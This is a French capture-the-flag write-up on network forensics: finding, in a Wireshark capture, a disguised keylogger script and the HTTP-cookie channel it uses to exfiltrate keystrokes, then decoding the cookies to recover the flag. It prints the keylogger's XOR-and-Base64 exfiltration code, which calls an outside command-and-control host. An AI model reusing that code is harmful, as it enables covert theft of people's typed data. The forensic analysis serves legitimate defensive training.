# Write-up — Briefing Concierge

## 1. Présentation du challenge

**Objectif :** analyser une capture réseau afin d'identifier un canal d'exfiltration, récupérer les données dissimulées dans le trafic, puis retrouver le flag.

Le fichier fourni dans l'archive est `traffic.pcapng`.

## 2. Analyse initiale de la capture

J'ouvre `traffic.pcapng` avec Wireshark et je commence par repérer les communications HTTP.

Le trafic intéressant met en évidence les éléments suivants :

| Élément | Valeur |
|---|---|
| Adresse IP de la victime | `192.168.1.141` |
| Adresse IP du serveur distant | `34.41.103.191` |
| Port du serveur | `8080` |
| Nom d'hôte HTTP | `byte-lotus-hotel.thm` |
| Ressource téléchargée | `/temp/updates.py` |

La victime contacte donc un serveur HTTP distant sur le port `8080`.

Pour isoler ce trafic dans Wireshark, on peut utiliser le filtre :

```wireshark
ip.addr == 34.41.103.191 && tcp.port == 8080
```

## 3. Récupération et analyse du script suspect

Dans la capture, une requête HTTP récupère le fichier :

```http
GET /temp/updates.py HTTP/1.1
Host: byte-lotus-hotel.thm:8080
```

En suivant le flux TCP correspondant (*Follow → TCP Stream*), on retrouve le contenu du script Python `updates.py`.

Les parties importantes sont les suivantes :

```python
import requests
import base64
from pynput import keyboard

C2_URL = "http://byte-lotus-hotel.thm:8080/"

def getkey():
    p1 = "H0t3lSt@ff0Nly"
    p2 = "K3epS3cr3t!"
    return p1 + p2

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def sendltr(character):
    raw_bytes = character.encode('utf-8')
    encrypted = xor(raw_bytes, getkey().encode('utf-8'))

    b64_string = base64.b64encode(encrypted).decode('utf-8')

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1",
        "Cookie": f"hotel_sess_state={b64_string}"
    }

    try:
        requests.get(C2_URL, headers=headers, timeout=0.5)
    except:
        pass
```

### Ce que fait le script

L'analyse du code permet de comprendre le mécanisme :

1. `pynput.keyboard` surveille les frappes clavier.
2. Chaque caractère est converti en octets UTF-8.
3. Le caractère est chiffré avec un XOR.
4. Le résultat est encodé en Base64.
5. La chaîne encodée est envoyée au serveur dans le cookie HTTP `hotel_sess_state`.

La clé XOR est construite en concaténant les deux chaînes :

```text
H0t3lSt@ff0Nly
K3epS3cr3t!
```

La clé complète est donc :

```text
H0t3lSt@ff0NlyK3epS3cr3t!
```

Il s'agit d'un keylogger qui exfiltre les caractères capturés au moyen de requêtes HTTP.

## 4. Identification du canal d'exfiltration

Après le téléchargement du script, la victime envoie une série de requêtes HTTP `GET` vers `/`.

Ces requêtes contiennent notamment :

```http
GET / HTTP/1.1
Host: byte-lotus-hotel.thm:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1
Cookie: hotel_sess_state=HA==
```

Le détail important est le cookie :

```text
hotel_sess_state
```

Sa valeur change d'une requête à l'autre. Elle ne correspond pas à une session web habituelle : elle transporte un caractère chiffré et encodé.

Dans Wireshark, le filtre suivant permet de retrouver les requêtes contenant ce cookie :

```wireshark
http.cookie contains "hotel_sess_state"
```

Il faut conserver l'ordre chronologique des requêtes, car chaque cookie transporte un caractère distinct du message.

## 5. Extraction et décodage des données

Le décodage s'effectue en deux opérations :

1. Décoder chaque valeur Base64.
2. Appliquer le XOR avec la clé récupérée dans le script.

Les 30 valeurs observées dans les cookies, dans l'ordre chronologique, sont :

```python
cookies = [
    "HA==", "AA==", "BQ==", "Mw==", "Hg==",
    "ew==", "Og==", "fA==", "Fw==", "eQ==",
    "Ow==", "Fw==", "Pw==", "fA==", "PA==",
    "Kw==", "IA==", "eQ==", "Jg==", "Lw==",
    "Fw==", "eA==", "Pg==", "LQ==", "Gg==",
    "Fw==", "MQ==", "eA==", "PQ==", "NQ=="
]
```

### Script de décodage Python

Le script suivant reproduit le décodage :

```python
import base64

key = b"H0t3lSt@ff0NlyK3epS3cr3t!"

cookies = [
    "HA==", "AA==", "BQ==", "Mw==", "Hg==",
    "ew==", "Og==", "fA==", "Fw==", "eQ==",
    "Ow==", "Fw==", "Pw==", "fA==", "PA==",
    "Kw==", "IA==", "eQ==", "Jg==", "Lw==",
    "Fw==", "eA==", "Pg==", "LQ==", "Gg==",
    "Fw==", "MQ==", "eA==", "PQ==", "NQ=="
]

resultat = ""

for cookie in cookies:
    encrypted = base64.b64decode(cookie)

    decrypted = bytes(
        byte ^ key[i % len(key)]
        for i, byte in enumerate(encrypted)
    )

    resultat += decrypted.decode("utf-8")

print("[+] Données récupérées :", resultat)
```

Résultat obtenu :

```text
THM{V3r4_1s_w4tch1ng_0veR_y0u}
```

**Pourquoi le XOR fonctionne-t-il ici ?**

Le script malveillant chiffre chaque caractère séparément. À chaque appel de `sendltr`, la fonction `xor()` recommence donc à l'index zéro de la clé. Comme chaque cookie ne contient qu'un seul caractère, il suffit d'effectuer le XOR avec le premier octet de la clé pour retrouver le caractère original.

## 6. Flag

```text
THM{V3r4_1s_w4tch1ng_0veR_y0u}
```

## 7. Conclusion

Ce challenge montre qu'un trafic HTTP apparemment ordinaire peut servir à exfiltrer discrètement des informations.

L'analyse du fichier `updates.py` a permis d'identifier un keylogger utilisant `pynput`. Les frappes sont chiffrées avec XOR, encodées en Base64, puis transmises une par une dans le cookie HTTP `hotel_sess_state`.

En récupérant les cookies dans l'ordre chronologique et en appliquant les opérations inverses, il est possible de reconstituer le texte original et d'obtenir le flag.

**Techniques utilisées :**
- Analyse de capture réseau avec Wireshark
- Inspection d'un flux TCP/HTTP
- Analyse statique d'un script Python
- Identification d'une exfiltration via cookie HTTP
- Décodage Base64
- Déchiffrement XOR
